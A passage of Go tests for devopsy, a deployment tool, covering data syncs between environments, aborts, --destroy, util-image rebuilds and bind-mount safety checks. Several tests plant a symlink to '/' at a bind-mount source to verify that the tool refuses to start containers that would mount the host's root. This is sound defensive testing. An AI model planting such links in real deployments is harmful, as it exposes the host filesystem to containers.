		t.Errorf("an end: %v %v", silent, err)
	}
}

// A first release whose sync aborted before writing anything does not go
// live: its services are not created on the child's empty data.
func TestSyncFirstAbortCreatesNothing(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	write(t, s.log+".shop-dev", "FAKE_ABSENT='app db'\n", 0o644)
	defer os.Remove(s.log + ".shop-dev")
	s.logs()
	out, code := s.run([]string{"FAIL_STOP=shop-prod"}, "@dev", "--release")
	docker, _ := s.logs()
	if code == 0 || s.current("dev") != "" || !strings.Contains(out, "before writing anything") {
		t.Fatalf("an aborted first sync (%d), current %q:\n%s", code, s.current("dev"), out)
	}
	if strings.Contains(out, "devopsy: creating") || strings.Contains(docker, "shop-dev compose -f "+filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "compose.yaml")+" up -d --wait") {
		t.Errorf("services created on an aborted first release:\n%s\n%s", out, docker)
	}
}

// A sync's end stopping its writers still records them when that stop fails
// partway (FAIL_STOP: its services stopped all the same): a completing sync
// starts what the record holds, and what it left out would stay down.
func TestSyncEndWritersStopFailsStillRecorded(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	dev := filepath.Join(s.root, "shop", "dev")
	gone := exec.Command("true")
	if err := gone.Run(); err != nil {
		t.Fatal(err)
	}
	write(t, filepath.Join(dev, remote.SyncTakenFile), "devopsy@one:prod 1.2\n"+remote.WriterLine("db", gone.Process.Pid, "running")+"\n", 0o644)
	write(t, s.log+".shop-dev", "FAIL_STOP=shop-dev\n", 0o644)
	s.logs()
	cmd := exec.Command(binary, "--sync-services", "finish", "partial")
	cmd.Dir = filepath.Join(dev, "current")
	cmd.Env = append(append([]string{}, s.env...), "COMPOSE_PROJECT_NAME=shop-dev", "PWD="+cmd.Dir)
	out, _ := cmd.CombinedOutput()
	docker, _ := s.logs()
	if !strings.Contains(docker, " stop ") {
		t.Fatalf("nothing stopped:\n%s\n%s", out, docker)
	}
	down := strings.Fields(readString(s.log + ".stopped.shop-dev"))
	record := readString(filepath.Join(dev, syncState))
	for _, d := range down {
		if d != "db" && !strings.Contains(record, "stop "+d+" ") {
			t.Errorf("%s is down, and not in the record %q:\n%s", d, record, out)
		}
	}
	if len(down) < 2 {
		t.Errorf("only %v down, nothing that depends on db to record:\n%s", down, out)
	}
}

// A partial copy ends whatever may still write into the child before
// anything else is decided on its data: the record the holder took names
// an import still running, whose devopsy is signalled (Linux's /proc says
// it is one), whose service is stopped (what docker exec started in it
// dies with it) and recorded, since it ran before the sync, and whose
// one-off is removed; and the sync's own containers go, never another
// sync's.
func TestSyncEndWriters(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	dev := filepath.Join(s.root, "shop", "dev")
	// An import's devopsy, still running: what isSyncImport looks for is
	// in its arguments and its directory, the child's (": " keeps sh
	// from exec'ing sleep). Another, in another environment (a pid
	// reused after a reboot), is left alone.
	imp := exec.Command("sh", "-c", "sleep 30; :", "devopsy", "--sync-services", "import", "db")
	imp.Dir = filepath.Join(dev, "current")
	other := exec.Command("sh", "-c", "sleep 30; :", "devopsy", "--sync-services", "import", "db")
	other.Dir = filepath.Join(s.root, "shop", "prod", "current")
	ended, otherEnded := make(chan error, 1), make(chan error, 1)
	for _, c := range []struct {
		cmd   *exec.Cmd
		ended chan error
	}{{imp, ended}, {other, otherEnded}} {
		if err := c.cmd.Start(); err != nil {
			t.Fatal(err)
		}
		go func() { c.ended <- c.cmd.Wait() }()
		defer func() { _ = c.cmd.Process.Kill() }()
	}
	write(t, filepath.Join(dev, remote.SyncTakenFile), "devopsy@one:prod 1.2\n"+remote.WriterLine("db", imp.Process.Pid, "running")+"\n"+remote.WriterLine("db", other.Process.Pid, "running")+"\n", 0o644)
	// The sync's own containers (its receive, a reset's wipe) go; another
	// sync's, and the parent's clone of this very sync (its side's, which
	// the push removes itself), stay.
	write(t, s.log+".shop-dev", "FAKE_ONEOFF=db\nFAKE_LEFT='devopsy-sync-1.2-receive:shop-dev:sync-1.2 devopsy-sync-1.2-wipe:shop-dev:sync-1.2 devopsy-sync-9.9-rsync-0:shop-dev:sync-9.9 devopsy-sync-parent-1.2-clone:shop-prod:source'\nFAKE_RM_IN_PROGRESS=1\n", 0o644)
	s.logs()
	cmd := exec.Command(binary, "--sync-services", "finish", "partial")
	cmd.Dir = filepath.Join(dev, "current")
	cmd.Env = append(append([]string{}, s.env...), "COMPOSE_PROJECT_NAME=shop-dev", "PWD="+cmd.Dir)
	out, _ := cmd.CombinedOutput()
	docker, _ := s.logs()
	for _, want := range []string{"rm -f devopsy-sync-1.2-receive", "rm -f shop-dev-db-run-1", " stop db"} {
		if !strings.Contains(docker, want) {
			t.Errorf("missing %q:\n%s\n%s", want, out, docker)
		}
	}
	if strings.Contains(docker, "devopsy-sync-9.9") {
		t.Errorf("another sync's container removed:\n%s", docker)
	}
	if !regexp.MustCompile(`rm -f [^\n]*devopsy-sync-1\.2-wipe`).MatchString(docker) {
		t.Errorf("the sync's wipe container not removed:\n%s", docker)
	}
	if strings.Contains(docker, "devopsy-sync-parent-1.2") {
		t.Errorf("the parent's clone removed by the child's holder:\n%s", docker)
	}
	// One whose removal Docker had under way already (the push's own,
	// cancelled) is gone all the same: no error.
	if strings.Contains(string(out), "already in progress") {
		t.Errorf("a removal already in progress said as an error:\n%s", out)
	}
	// app, depending on db, stops with it, recorded.
	if rec := readString(filepath.Join(dev, ".devopsy-sync.services")); !strings.Contains(rec, "stop db ") || !strings.Contains(rec, "stop app ") || !strings.Contains(docker, " stop db app\n") {
		t.Errorf("the stopped db and app not recorded: %q\n%s", rec, docker)
	}
	if _, err := os.Stat("/proc/self/cmdline"); err == nil {
		select {
		case <-ended:
		case <-time.After(20 * time.Second):
			t.Errorf("the import still runs:\n%s", out)
		}
		select {
		case <-otherEnded:
			t.Errorf("another environment's import was ended:\n%s", out)
		default:
		}
	}
}

// A sync hook runs in the foreground: what it leaves running in the
// background ends when it returns, said, killed past hookGrace when it
// ignores SIGTERM, and the hook still succeeds.
func TestSyncHookLeftovers(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	pidFile := filepath.Join(t.TempDir(), "pid")
	write(t, filepath.Join(s.dot, "capabilities", "data", "finish"), "#!/bin/sh\n[ \"$1 $2\" = \"child go\" ] || exit 0\n(trap '' TERM; exec sleep 30) >/dev/null 2>&1 &\necho $! >"+pidFile+"\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--sync", "--yes"); code != 0 || !strings.Contains(out, "left processes running: ending them") {
		t.Fatalf("a hook leaving a process (%d):\n%s", code, out)
	}
	pid, err := strconv.Atoi(strings.TrimSpace(readString(pidFile)))
	if err != nil {
		t.Fatalf("pid: %v", err)
	}
	// Gone, or a zombie nothing reaps (a container's init may not).
	alive := func() bool {
		if stat, err := os.ReadFile("/proc/" + strconv.Itoa(pid) + "/stat"); err == nil {
			_, rest, _ := strings.Cut(string(stat), ") ")
			return !strings.HasPrefix(rest, "Z")
		}
		return syscall.Kill(pid, 0) == nil
	}
	deadline := time.Now().Add(5 * time.Second)
	for alive() {
		if time.Now().After(deadline) {
			_ = syscall.Kill(pid, syscall.SIGKILL)
			t.Fatalf("the hook's background process %d still runs", pid)
		}
		time.Sleep(100 * time.Millisecond)
	}
}

// --destroy of a child whose sync's holder was killed outright (its
// record left) ends the sync's writers before taking anything down, so
// nothing writes into mnt while it is emptied.
func TestDestroyEndsWriters(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	write(t, filepath.Join(s.root, "shop", "dev", remote.SyncStartedFile), "devopsy@one:prod 1.2\n", 0o644)
	// Every container of devopsy's this environment has goes, whatever
	// it does (another sync's into it, a snapshot's: --destroy holds every
	// lock, so each is a leftover); never another environment's
	// (shop-dev-eu's, shop-dev-1's).
	write(t, s.log+".shop-dev", "FAKE_LEFT='devopsy-sync-1.2-rsync-0:shop-dev:sync-1.2 devopsy-import-shop-dev-42-extract-0:shop-dev:import devopsy-import-shop-dev-eu-42-extract-0:shop-dev-eu:import devopsy-owners-shop-dev-42-0:shop-dev:owners devopsy-owners-shop-dev-1-42-0:shop-dev-1:owners devopsy-sync-9.9-rsync-0:shop-dev:sync-9.9 devopsy-snapshot-shop-dev-1-tar:shop-dev:snapshot'\n", 0o644)
	s.logs()
	out, code := s.run(nil, "@dev", "--destroy", "--yes")
	docker, _ := s.logs()
	// And an --import's container a killed devopsy left, and an owners'
	// step's: not Compose's.
	removed := func(name string) int {
		if m := regexp.MustCompile(`rm -f [^\n]*` + regexp.QuoteMeta(name) + `( |\n)`).FindStringIndex(docker); m != nil {
			return m[0]
		}
		return -1
	}
	rm, rmImport, rmOwners, down := removed("devopsy-sync-1.2-rsync-0"), removed("devopsy-import-shop-dev-42-extract-0"), removed("devopsy-owners-shop-dev-42-0"), strings.Index(docker, " down ")
	if code != 0 || rm < 0 || rmImport < 0 || rmOwners < 0 || down < 0 || rm > down || rmImport > down || rmOwners > down {
		t.Errorf("--destroy with a sync's record left (%d):\n%s\n%s", code, out, docker)
	}
	for _, own := range []string{"devopsy-sync-9.9-rsync-0", "devopsy-snapshot-shop-dev-1-tar"} {
		if i := removed(own); i < 0 || i > down {
			t.Errorf("--destroy did not remove %s before down:\n%s", own, docker)
		}
	}
	for _, other := range []string{"devopsy-import-shop-dev-eu-42-extract-0", "devopsy-owners-shop-dev-1-42-0"} {
		if removed(other) >= 0 {
			t.Errorf("--destroy removed %s, not its own:\n%s", other, docker)
		}
	}
}

// devopsy --util-image, which every use of the util image goes through
// (in Go, or from a script): built when missing, a failure failing;
// rebuilt with its base pulled and no cache once older than a week, the
// image it replaced removed (never with -f), a failure only warning.
func TestUtilImage(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	df := s.log + ".dockerfile"
	built := func() string { b, _ := os.ReadFile(s.log + ".util"); os.Remove(s.log + ".util"); return string(b) }

	out, code := s.run(nil, "--util-image")
	docker, _ := s.logs()
	if code != 0 || strings.Contains(docker, " build ") || strings.Contains(out, "devopsy-util") {
		t.Errorf("fresh (%d):\n%s\n%s", code, out, docker)
	}

	old := []string{"FAKE_UTIL_CREATED=2026-10-01T10:00:00.123456789Z"}
	out, code = s.run(old, "--util-image")
	docker, _ = s.logs()
	built()
	if dockerfile, _ := os.ReadFile(df); code != 0 || !strings.Contains(out, "updating devopsy.internal/util:5, built over a week ago") ||
		!strings.Contains(docker, " build -q --pull --no-cache -t devopsy.internal/util:5 -\n") || !strings.Contains(docker, " image rm sha256:old\n") ||
		string(dockerfile) != "FROM alpine:3\nRUN apk add --no-cache rsync tar findutils coreutils zstd acl\n" {
		t.Errorf("a week old (%d):\n%s\n%s\n%s", code, out, docker, dockerfile)
	}

	out, code = s.run(append(old, "FAIL_UTIL_BUILD=1"), "--util-image")
	docker, _ = s.logs()
	if code != 0 || !strings.Contains(out, "warning: updating devopsy.internal/util:5 failed: going on with the one there") || strings.Contains(docker, " image rm ") {
		t.Errorf("a failed rebuild (%d):\n%s\n%s", code, out, docker)
	}

	missing := []string{"FAKE_UTIL_MISSING=1"}
	out, code = s.run(missing, "--util-image")
	docker, _ = s.logs()
	built()
	if code != 0 || !strings.Contains(out, "building devopsy.internal/util:5") || !strings.Contains(docker, " build -q -t devopsy.internal/util:5 -\n") || strings.Contains(docker, " image rm ") {
		t.Errorf("missing (%d):\n%s\n%s", code, out, docker)
	}
	out, code = s.run(append(missing, "FAIL_UTIL_BUILD=1"), "--util-image")
	if code != 1 || !strings.Contains(out, "error: building devopsy.internal/util:5: exit status 1") {
		t.Errorf("missing, its build failing (%d):\n%s", code, out)
	}
}

// parentChanged says whether the parent's side ran a compose command
// that changes anything: its reads (config, ps) do not.
func parentChanged(docker string) bool {
	for _, line := range strings.Split(docker, "\n") {
		if strings.HasPrefix(line, "shop-prod compose") && !strings.Contains(line, " config ") && !strings.Contains(line, " ps ") && !strings.HasSuffix(line, " config --format json") {
			return true
		}
	}
	return false
}

// A complete copy makes again what ran through it (devopsy.data.stop
// never, a volumes service the child guard lets run) when its image
// changed, as it makes what was stopped: its hold gone with the data, it
// would go on running the held image on the copy until the run step, the
// finish hook first. A service without data keeps its container. Containers
// Docker does not list fail the finish, which starts nothing: each would run
// on whatever image it has (images.Recreate).
func TestSyncFinishRecreatesRunning(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	write(t, filepath.Join(s.root, "shop", "dev", s.current("dev"), "devopsy-compose.yaml"),
		"services:\n  \"app\":\n    labels:\n      \"devopsy.digest\": \"y@sha256:own\"\n  \"worker\":\n    labels:\n      \"devopsy.digest\": \"y@sha256:own\"\n", 0o644)
	write(t, s.log+".containers.shop-dev", "app y@sha256:held\nworker y@sha256:held\n", 0o644)
	write(t, s.log+".shop-dev", "FAKE_WORKER=none\n", 0o644)
	finish := func(env ...string) ([]byte, error) {
		cmd := exec.Command(binary, "--sync-services", "finish", "go")
		cmd.Dir = filepath.Join(s.root, "shop", "dev", "current")
		cmd.Env = append(append(append([]string{}, s.env...), "COMPOSE_PROJECT_NAME=shop-dev", "PWD="+cmd.Dir), env...)
		return cmd.CombinedOutput()
	}
	out, err := finish("FAKE_PS_FAILS=1")
	docker, _ := s.logs()
	if err == nil || strings.Contains(docker, " up ") || strings.Contains(docker, " start ") {
		t.Errorf("finish go with no listing (%v): it must fail, starting nothing:\n%s\n%s", err, out, docker)
	}
	out, err = finish()
	docker, _ = s.logs()
	if err != nil || !strings.Contains(docker, "up -d --no-deps --wait app") || strings.Contains(docker, "--wait app worker") || strings.Contains(docker, "--wait worker") {
		t.Errorf("finish go (%v): app must be made again, worker left:\n%s\n%s", err, out, docker)
	}
}

// Labels of the parent that cannot be read refuse a sync in its preflight,
// before anything stops: no window would land as data of no version.
// Compose's words go inside devopsy's error, never a raw line of their own.
func TestSyncParentLabelsUnreadable(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	write(t, s.log+".shop-prod", "FAIL_CONFIG=shop-prod\n", 0o644)
	out, code := s.run(nil, "@dev", "--sync", "--yes")
	docker, _ := s.logs()
	if code == 0 || !strings.Contains(out, "could not read the labels of") || strings.Contains(docker, "shop-dev compose") && strings.Contains(docker, " stop ") ||
		!strings.Contains(out, ": compose config: no such file: compose.yaml\n") || strings.Contains(out, "\nno such file") {
		t.Errorf("a sync whose parent's labels cannot be read (%d):\n%s\n%s", code, out, docker)
	}
}

// Bug: finish abort recreates, like finish go, every stopped service
// whose container's devopsy.digest differs from the current release's
// devopsy-compose.yaml (images.Recreate). In a release that syncs,
// current is already the new release, not live, whose file holds its
// data services on what it fetched (img record skips the child's own
// check of a service the parent's data covers), while the containers
// are the previous release's: an abort (Ctrl-C, the push refusing)
// recreates the child's database on the new release's image over its
// own data, a series bump or a lowered pin (a downgrade) included, and
// img ran then records it. Abort starts nothing new (plan, part 9).
func TestSyncAbortRecreatesNothing(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	// The new release, current while its sync runs: its file holds db on
	// what it fetched; db's container is the previous release's.
	write(t, filepath.Join(s.root, "shop", "dev", s.current("dev"), "devopsy-compose.yaml"),
		"services:\n  \"db\":\n    image: \"y@sha256:new\"\n    labels:\n      \"devopsy.digest\": \"y@sha256:new\"\n", 0o644)
	write(t, s.log+".containers.shop-dev", "db y@sha256:old\n", 0o644)
	// The record of a sync whose prepare settled (its sync line): its abort restores it whole.
	write(t, filepath.Join(s.root, "shop", "dev", ".devopsy-sync.services"), "sync 1.2\nstop db sync.1\n", 0o644)
	cmd := exec.Command(binary, "--sync-services", "finish", "abort")
	cmd.Dir = filepath.Join(s.root, "shop", "dev", "current")
	cmd.Env = append(append([]string{}, s.env...), "COMPOSE_PROJECT_NAME=shop-dev", "PWD="+cmd.Dir, "FAKE_DB_DOWN=1", remote.SyncIDEnv+"=1.2")
	out, err := cmd.CombinedOutput()
	docker, _ := s.logs()
	if err != nil || !strings.Contains(docker, " start db") || strings.Contains(docker, "up -d --no-deps --wait db") {
		t.Errorf("finish abort (%v): db must start as it was, never be recreated on the release's image:\n%s\n%s", err, out, docker)
	}
}

// The restart after a failed run step brings the previous release back
// on the data as it is then, which a release that syncs changed between
// the two. A release and a rollback refuse a bind source a symbolic link
// in its entry leads out of (the mounts check, --check-mounts restored),
// and a sync's finish refuses to start the new release's code on one;
// the previous release's code, whose binds may differ from the new one's
// (here app binding mnt/storage/public below an entry nobody owns, a
// bind the new release dropped, as the mounts check's fix says), is
// restarted without any of them, and Docker mounts the host's root into
// its app at that start.
func TestRestartAfterFailedRunChecksLeavingBinds(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	write(t, s.log+".shop-dev", "FAKE_APP_MOUNT2=/storage/public\n", 0o644)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("dev's first release (%d):\n%s", code, out)
	}
	first := s.current("dev")
	// Only the first release's code binds below the entry (the fake reads
	// the compose file's release through current).
	write(t, s.log+".shop-dev", `case $(readlink -f "$(dirname "${3:-/}")") in *"/dev/`+first+`/"*) FAKE_APP_MOUNT2=/storage/public ;; esac`+"\n", 0o644)
	// Meanwhile the parent's app wrote a link in its entry.
	if err := os.Symlink("/", filepath.Join(s.mnt("prod"), "storage", "public")); err != nil {
		t.Fatal(err)
	}
	out, code := s.run([]string{"FAKE_FAIL_DEPLOY=1"}, "@dev", "--release-sync", "--yes")
	target, err := os.Readlink(filepath.Join(s.mnt("dev"), "storage", "public"))
	if code == 0 || err != nil || target != "/" || s.current("dev") != first {
		t.Fatalf("the release that syncs with a failing run step (%d), current %s (was %s), mnt/storage/public -> %q (%v):\n%s", code, s.current("dev"), first, target, err, out)
	}
	if strings.Contains(out, "restarting "+strings.TrimPrefix(first, "releases/")+" with its own run step") {
		t.Errorf("the previous release, whose app binds mnt/storage/public, was restarted on the synced data, where that is the parent's link to %s: Docker mounts that path of the host into app:\n%s", target, out)
	}
}

// An import on a target stops its set, then starts it again on the same
// data: on data where a bind source already leads out of its entry
// through a link (one the import does not replace), the start gate
// refuses that start, so the import must refuse before it stops anything,
// as a take and an export do (check everything before changing
// anything), never leave the set down under its mark with the data in.
func TestImportRefusesLeavingBindsBeforeStopping(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	// app, without data, depends on db: an import of db stops it with db.
	write(t, s.log+".shop-prod", "FAKE_APP=none\nFAKE_APP_MOUNT2=/storage/public\n", 0o644)
	s.releaseProd(nil)
	if err := os.Symlink("/", filepath.Join(s.mnt("prod"), "storage", "public")); err != nil {
		t.Fatal(err)
	}
	s.logs()
	_, errs, code := s.runIO(nil, tarOf(t, map[string]string{"db/x": "x"}), "@prod", "--import", "db", "--yes")
	docker, _ := s.logs()
	stopped := strings.TrimSpace(readString(s.log + ".stopped.shop-prod"))
	if code == 0 || stopped != "" || readString(filepath.Join(s.mnt("prod"), "db", "ibdata")) != "rows\n" || fileExists(filepath.Join(s.root, "shop", "prod", remote.SyncIncompleteFile)) {
		t.Errorf("an import on data with a link out of its entry at a bind source (%d) left %q stopped, db's data %q:\n%s\n%s", code, stopped, readString(filepath.Join(s.mnt("prod"), "db", "ibdata")), errs, docker)
	}
}

// A child's prepare stops its set before the copy, and its finish starts
// it again: on data where a bind source already leads out of its entry
// through a link in an entry the copy does not replace, finish go refuses
// that start, so the prepare must refuse before anything stops on either
// side (its holder runs before the parent's push), never leave the child
// down and marked, the parent stopped for a copy that could not be used.
func TestSyncChildRefusesLeavingBindsBeforeStopping(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	// The child's app binds below an entry of its own that the parent has
	// not (cache): nothing of the copy replaces it.
	write(t, s.log+".shop-dev", "FAKE_APP_MOUNT2=/cache/public\n", 0o644)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev's release (%d):\n%s", code, out)
	}
	if err := os.MkdirAll(filepath.Join(s.mnt("dev"), "cache"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/", filepath.Join(s.mnt("dev"), "cache", "public")); err != nil {
		t.Fatal(err)
	}
	s.logs()
	out, code := s.run(nil, "@dev", "--sync", "--yes")
	docker, _ := s.logs()
	stoppedDev, stoppedProd := strings.TrimSpace(readString(s.log+".stopped.shop-dev")), strings.TrimSpace(readString(s.log+".stopped.shop-prod"))
	if code == 0 || stoppedDev != "" || stoppedProd != "" || fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)) {
		t.Errorf("a sync into a child with a link out of its entry at a bind source (%d) left %q stopped on the child, %q on the parent, marked %v:\n%s\n%s", code, stoppedDev, stoppedProd, fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)), out, docker)
	}
}

// The child's check before stopping names --reset as a way to start the
// child over without the link, one of its numbered fixes beside the
// mounts check's own, and a reset skips it, since its wipe
// removes the link: here dev's app binds mnt/cache/public, a link to /
// in an entry the parent has not, so a sync is refused, and the reset
// wipes it and copies prod's data, nothing left stopped or marked.
func TestSyncResetWipesLeavingBind(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	write(t, s.log+".shop-dev", "FAKE_APP_MOUNT2=/cache/public\n", 0o644)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev's release (%d):\n%s", code, out)
	}
	if err := os.MkdirAll(filepath.Join(s.mnt("dev"), "cache"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/", filepath.Join(s.mnt("dev"), "cache", "public")); err != nil {
		t.Fatal(err)
	}
	if out, code := s.run(nil, "@dev", "--sync", "--yes"); code == 0 || !strings.Contains(out, "to fix it, do one of these:") || !strings.Contains(out, "2. start it over from its parent") || !strings.Contains(out, "$ devopsy @dev --reset") {
		t.Fatalf("a sync into a child with a link out of its entry at a bind source (%d):\n%s", code, out)
	}
	s.logs()
	out, code := s.run(nil, "@dev", "--reset", "--yes")
	docker, _ := s.logs()
	stoppedDev, stoppedProd := strings.TrimSpace(readString(s.log+".stopped.shop-dev")), strings.TrimSpace(readString(s.log+".stopped.shop-prod"))
	if code != 0 || !strings.Contains(docker, " down ") || !strings.Contains(docker, "-wipe ") || stoppedDev != "" || stoppedProd != "" || fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)) || fileExists(filepath.Join(s.mnt("dev"), "cache")) || readString(filepath.Join(s.mnt("dev"), "storage", "file.txt")) != "from prod\n" {
		t.Errorf("a reset of a child with a link out of its entry at a bind source (%d) left %q stopped on the child, %q on the parent, marked %v, cache there %v:\n%s\n%s", code, stoppedDev, stoppedProd, fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)), fileExists(filepath.Join(s.mnt("dev"), "cache")), out, docker)
	}
}

// An export on a target checks the start gate before it stops its set,
// for the start that follows: with the set down already (app and db
// exited) it stops nothing and starts nothing, so a link out of its
// entry at a bind source is no reason to refuse the read of the data.
func TestExportNothingRunningIgnoresLeavingBinds(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, s.log+".shop-prod", "FAKE_APP_MOUNT2=/storage/public\n", 0o644)
	s.releaseProd(nil)
	if err := os.Symlink("/", filepath.Join(s.mnt("prod"), "storage", "public")); err != nil {
		t.Fatal(err)
	}
	write(t, s.log+".stopped.shop-prod", "app\ndb\n", 0o644)
	s.logs()
	stdout, errs, code := s.runIO(nil, nil, "@prod", "--export", "db")
	docker, _ := s.logs()
	if code != 0 || len(stdout) == 0 || strings.Contains(docker, " stop ") || strings.Contains(docker, " start ") {
		t.Errorf("an export with its set down on data with a link out of its entry at a bind source (%d), %d bytes:\n%s\n%s", code, len(stdout), errs, docker)
	}
}

// A feature only the activation needs (leaving-binds: the mounts check's
// words every activation calls) refuses a
// release before anything changes on the server: the upload's own needs
// are the server's, so the project must not be uploaded first and the
// activation's prelude refuse it then, leaving a pending release
// directory, INCOMPLETE and newer than current, which remove failed never
// takes and pruning only once it is older than the keep-th live release.
func TestOlderServerActivationRefusesBeforeUpload(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	old := filepath.Join(filepath.Dir(s.root), "old")
	write(t, filepath.Join(old, "devopsy"), "#!/bin/sh\nif [ \"$1\" = --release-settings ]; then "+binary+" --release-settings | sed 's/ "+remote.ReleaseSnapshotsFeature+" / /'; exit; fi\nexec "+binary+" \"$@\"\n", 0o755)
	var env []string
	for _, kv := range s.env {
		if v, ok := strings.CutPrefix(kv, "PATH="); ok {
			kv = "PATH=" + old + ":" + v
		}
		env = append(env, kv)
	}
	releases := filepath.Join(s.root, "shop", "prod", "releases")
	before, _ := os.ReadDir(releases)
	cmd := exec.Command(binary, "@prod", "--release")
	cmd.Dir = s.project
	cmd.Env = env
	cmd.Stdin = strings.NewReader("")
	outb, _ := cmd.CombinedOutput()
	out, code := string(outb), cmd.ProcessState.ExitCode()
	after, _ := os.ReadDir(releases)
	if code == 0 || !strings.Contains(out, "the server's devopsy lacks what this needs ("+remote.ReleaseSnapshotsFeature+")") {
		t.Fatalf("a release on a server lacking %s (%d):\n%s", remote.ReleaseSnapshotsFeature, code, out)
	}
	if len(after) != len(before) {
		t.Errorf("a release refused for %s left a release directory behind (%d releases, %d before):\n%s", remote.ReleaseSnapshotsFeature, len(after), len(before), out)
	}
}

// An upload checks its activation's needs (remote.Call's AlsoNeeds), so a
// server lacking one refuses before anything changes: before the upload,
// but only then, after everything else a release does first. A child's
// first release to a server lacking release-snapshots (where every
// activation is refused) runs its local before steps (the
// project's: a build and push, a notice) and writes the parent's
// inherited variables into the child's shared/inherit.env, creating its
// directory, and only then is refused: the needs are known before any
// session, and the server's devopsy says what it has in the first one
// (the child's current check), so nothing of the release should run on
// a server that refuses it.
func TestOlderServerRefusesBeforeBeforeSteps(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "config.yaml"), "project: shop\ndefaults:\n  mode: image\n  release: deploy\nenvironments:\n  prod: {inherit: [SHARED_KEY]}\n  dev: {parent: prod, release: {before: [local: deploy], run: deploy}}\n", 0o644)
	s.releaseProd(nil)
	write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "SHARED_KEY=from-prod\n", 0o644)
	old := filepath.Join(filepath.Dir(s.root), "old")
	write(t, filepath.Join(old, "devopsy"), "#!/bin/sh\nif [ \"$1\" = --release-settings ]; then "+binary+" --release-settings | sed 's/ "+remote.ReleaseSnapshotsFeature+" / /'; exit; fi\nexec "+binary+" \"$@\"\n", 0o755)
	var env []string
	for _, kv := range s.env {
		if v, ok := strings.CutPrefix(kv, "PATH="); ok {
			kv = "PATH=" + old + ":" + v
		}
		env = append(env, kv)
	}
	cmd := exec.Command(binary, "@dev", "--release")
	cmd.Dir = s.project
	cmd.Env = env
	cmd.Stdin = strings.NewReader("")
	outb, _ := cmd.CombinedOutput()
	out, code := string(outb), cmd.ProcessState.ExitCode()
	if code == 0 || !strings.Contains(out, "the server's devopsy lacks what this needs ("+remote.ReleaseSnapshotsFeature+")") {
		t.Fatalf("a child's first release on a server lacking %s (%d):\n%s", remote.ReleaseSnapshotsFeature, code, out)
	}
	if strings.Contains(out, "running the local step 'devopsy deploy' (before)") {
		t.Errorf("the release ran its local before step before the server refused it:\n%s", out)
	}
	if dev := filepath.Join(s.root, "shop", "dev"); fileExists(dev) {
		t.Errorf("the release wrote %s before the server refused it (inherit.env: %v):\n%s", dev, fileExists(filepath.Join(dev, "shared", remote.InheritFile)), out)
	}
}

// A sync's push checks the parent's start gate before it stops the
// parent's set, for the start that follows, as an export does: with the
// set down already (app and db exited, a parent in maintenance) it stops
// nothing there and starts nothing, so a link out of its entry at a bind
// source on the parent is no reason to refuse the copy.
func TestSyncPushNothingRunningIgnoresLeavingBinds(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, s.log+".shop-prod", "FAKE_APP_MOUNT2=/storage/public\n", 0o644)
	s.releaseProd(nil)
	if err := os.Symlink("/", filepath.Join(s.mnt("prod"), "storage", "public")); err != nil {
		t.Fatal(err)
	}
	write(t, s.log+".stopped.shop-prod", "app\ndb\n", 0o644)
	s.logs()
	out, code := s.run(nil, "@dev", "--release")
	if code != 0 || strings.Contains(out, "nothing started") || readString(filepath.Join(s.mnt("dev"), "storage", "file.txt")) != "from prod\n" {
		t.Errorf("a child's first release from a parent with its set down and a link out of its entry at a bind source (%d):\n%s", code, out)
	}
}

// An app writes links in its own data that point where it sees that data
// in its container (storage/latest -> /app/storage/file.txt): a sync
// copies them as they are, a snapshot's restore takes them (anyTarget:
// "an app's absolute links made every snapshot unrestorable"), and an
